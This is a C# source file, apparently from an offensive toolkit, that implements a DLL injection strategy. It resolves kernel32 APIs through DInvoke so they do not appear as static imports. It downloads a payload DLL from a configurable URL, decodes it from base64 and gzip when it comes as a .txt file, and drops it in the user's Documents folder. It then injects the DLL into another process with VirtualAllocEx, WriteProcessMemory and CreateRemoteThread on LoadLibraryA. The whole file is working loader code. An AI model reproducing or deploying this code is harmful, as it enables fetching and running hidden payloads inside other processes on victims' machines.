using System;
using System.Diagnostics;
using System.Net;
using System.Runtime.InteropServices;
using System.Text;
using System.Collections.Generic;
using System.Threading.Tasks;
using System.Net.Http;
using System.Configuration.Assemblies;
using System.Reflection;
using DInvoke.Data;
using DInvoke.ManualMap;
using System.IO;
using System.IO.Compression;

namespace Injection
{
    class ProgramDllInjection : InjectionStrategyAbstract
    {

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr OpenProcessDelegate(uint processAccess, bool bInheritHandle, int processId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr VirtualAllocExDelegate(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool WriteProcessMemoryDelegate(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr CreateRemoteThreadDelegate(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr GetProcAddressDelegate(IntPtr hModule, string procName);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr GetModuleHandleDelegate(string lpModuleName);

        public override void Inject<T, U>(EncryptedPayload<T,U> encryptedPayload)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }

        private static readonly HttpClient client = new HttpClient();

        private async Task<byte[]> download()
        {
            HttpResponseMessage response = await client.GetAsync(this.downloadUrl);
            response.EnsureSuccessStatusCode();
            return await response.Content.ReadAsByteArrayAsync();
        }

        const uint PROCESS_ALL_ACCESS = 0x001F0FFF;
        const uint MEM_COMMIT = 0x1000;
        const uint MEM_RESERVE = 0x2000;
        const uint PAGE_EXECUTE_READWRITE = 0x40;        

        private byte [] getDllName()
        {
            byte[] dllName = null;
            if (!string.IsNullOrEmpty(this.payloadLoadPath))
            {
                // dllBytes will now contain either the direct path to the DLL or the downloaded DLL path
                if (this.payloadLoadPath.Contains(":")) //direct path like c:\windows\tasks\payload.dll
                {                    
                    Console.WriteLine("Payload name contains a colon, which may indicate an absolute path: " + this.payloadLoadPath);
                    Console.WriteLine("Loading the dll directly");
                    if (this.payloadLoadPath.EndsWith(".txt")) {
                        byte [] fileBytes = File.ReadAllBytes(this.payloadLoadPath);
                        byte [] dllBytes = decodeDllBytes(fileBytes);
                        string newFilePath = Path.ChangeExtension(this.payloadLoadPath, null);
                        File.WriteAllBytes(newFilePath, dllBytes);
                        dllName = Encoding.Default.GetBytes(newFilePath + "\0");
                    }
                    else if (this.payloadLoadPath.EndsWith(".dll"))
                    {
                        dllName = Encoding.Default.GetBytes(this.payloadLoadPath + "\0");
                    }
                    else
                    {
                        Console.WriteLine("Unsupported payload file type: " + this.payloadLoadPath);
                    }

                }
                else { 
                    // Download the DLL from the specified URL
                    byte [] downloadedBytes = download().GetAwaiter().GetResult();
                    byte [] dllBytes = decodeDllBytes(downloadedBytes);
                    //given something like payload.dll, so try to download using the download url instead
                    string payloadName = Path.GetFileName(this.payloadLoadPath);                    
                    payloadName = Path.ChangeExtension(payloadName, ".dll");
                    String dllNameString = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments) + "\\" + payloadName;
                    if (dllBytes != null) {
                        Console.WriteLine("Writing DLL bytes to local path: " + dllNameString);
                        File.WriteAllBytes(dllNameString, dllBytes);
                        dllName = Encoding.Default.GetBytes(dllNameString+ "\0");

                    }
                    else
                    {
                        Console.WriteLine("Failed to download DLL bytes from URL: " + this.downloadUrl);
                    }
                }  
            }
            else {
                Console.WriteLine("Current does nothig");
            }
            return dllName;
        }

        private byte[] decodeDllBytes(byte [] data)
        {
            if (this.downloadUrl.EndsWith(".txt")) {
                Console.WriteLine("Decoding DLL bytes from base64 and decompressing.");
                String base64String = System.Text.Encoding.UTF8.GetString(data);
                byte [] decodedBytes = Convert.FromBase64String(base64String);
                System.IO.Compression.GZipStream gzip = new System.IO.Compression.GZipStream(new MemoryStream(decodedBytes), System.IO.Compression.CompressionMode.Decompress);
                using (MemoryStream ms = new MemoryStream())
                {
                    gzip.CopyTo(ms);
                    this.dllBytes = ms.ToArray();
                }
                Console.WriteLine("Decoded and decompressed DLL bytes.");
            }
            else
            {
                this.dllBytes = data;
            }
            return this.dllBytes;

        }
        private byte[] dllName;
        private byte[] dllBytes;
        public override void run()
        {

            if (string.IsNullOrEmpty(this.downloadUrl)) {
                Console.WriteLine("Error: Download URL is not set.");
                return;
            }
            
            IntPtr pOpenProcess = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "OpenProcess");
            OpenProcessDelegate OpenProcess = (OpenProcessDelegate)Marshal.GetDelegateForFunctionPointer(pOpenProcess, typeof(OpenProcessDelegate));

            IntPtr pVirtualAllocEx = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "VirtualAllocEx");
            VirtualAllocExDelegate VirtualAllocEx = (VirtualAllocExDelegate)Marshal.GetDelegateForFunctionPointer(pVirtualAllocEx, typeof(VirtualAllocExDelegate));

            IntPtr pWriteProcessMemory = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "WriteProcessMemory");
            WriteProcessMemoryDelegate WriteProcessMemory = (WriteProcessMemoryDelegate)Marshal.GetDelegateForFunctionPointer(pWriteProcessMemory, typeof(WriteProcessMemoryDelegate));

            IntPtr pCreateRemoteThread = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "CreateRemoteThread");
            CreateRemoteThreadDelegate CreateRemoteThread = (CreateRemoteThreadDelegate)Marshal.GetDelegateForFunctionPointer(pCreateRemoteThread, typeof(CreateRemoteThreadDelegate));

            IntPtr pGetProcAddress = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "GetProcAddress");
            GetProcAddressDelegate GetProcAddress = (GetProcAddressDelegate)Marshal.GetDelegateForFunctionPointer(pGetProcAddress, typeof(GetProcAddressDelegate));

            IntPtr pGetModuleHandle = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "GetModuleHandleA");
            GetModuleHandleDelegate GetModuleHandle = (GetModuleHandleDelegate)Marshal.GetDelegateForFunctionPointer(pGetModuleHandle, typeof(GetModuleHandleDelegate));

            int pid = GetProcessId();
            if (pid == -1)
            {
                return;
            }

            IntPtr hProcess = OpenProcess(0x001F0FFF, false, pid);
            IntPtr addr = IntPtr.Zero;
            IntPtr outSize;
            this.dllName = getDllName();
            if (this.dllName == null) 
            {
                Console.WriteLine("Error: DLL name is null.");
                return;
            }
            IntPtr hThread = IntPtr.Zero;
            if (!string.IsNullOrEmpty(this.payloadLoadPath))            
            {
                addr = VirtualAllocEx(hProcess, IntPtr.Zero, 0x1000, 0x3000, 0x40);
                Console.WriteLine("Using LoadLibraryA to inject DLL with name: " + System.Text.Encoding.ASCII.GetString(this.dllName));
                Boolean res = WriteProcessMemory(hProcess, addr, this.dllName, this.dllName.Length, out outSize);
                if (!checkWriteProcessMemeoryResult(res))
                {
                    return;
                }
                IntPtr loadLib = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
                hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, loadLib, addr, 0, IntPtr.Zero);
            }
            else
            {
                Console.WriteLine("Currently not implemented.");
            }
        }

        bool checkWriteProcessMemeoryResult(Boolean res)
        {
            if (!res)
            {
                Console.WriteLine("Error: Failed to write DLL to process memory.");
                Console.WriteLine("DLL bytes length: " + (this.dllBytes != null ? this.dllBytes.Length.ToString() : "null"));
                int errorCode = Marshal.GetLastWin32Error();
                Console.WriteLine($"WriteProcessMemory failed. Windows Error Code: {errorCode}");
                return false;
            }
            return true;
        }
    }
}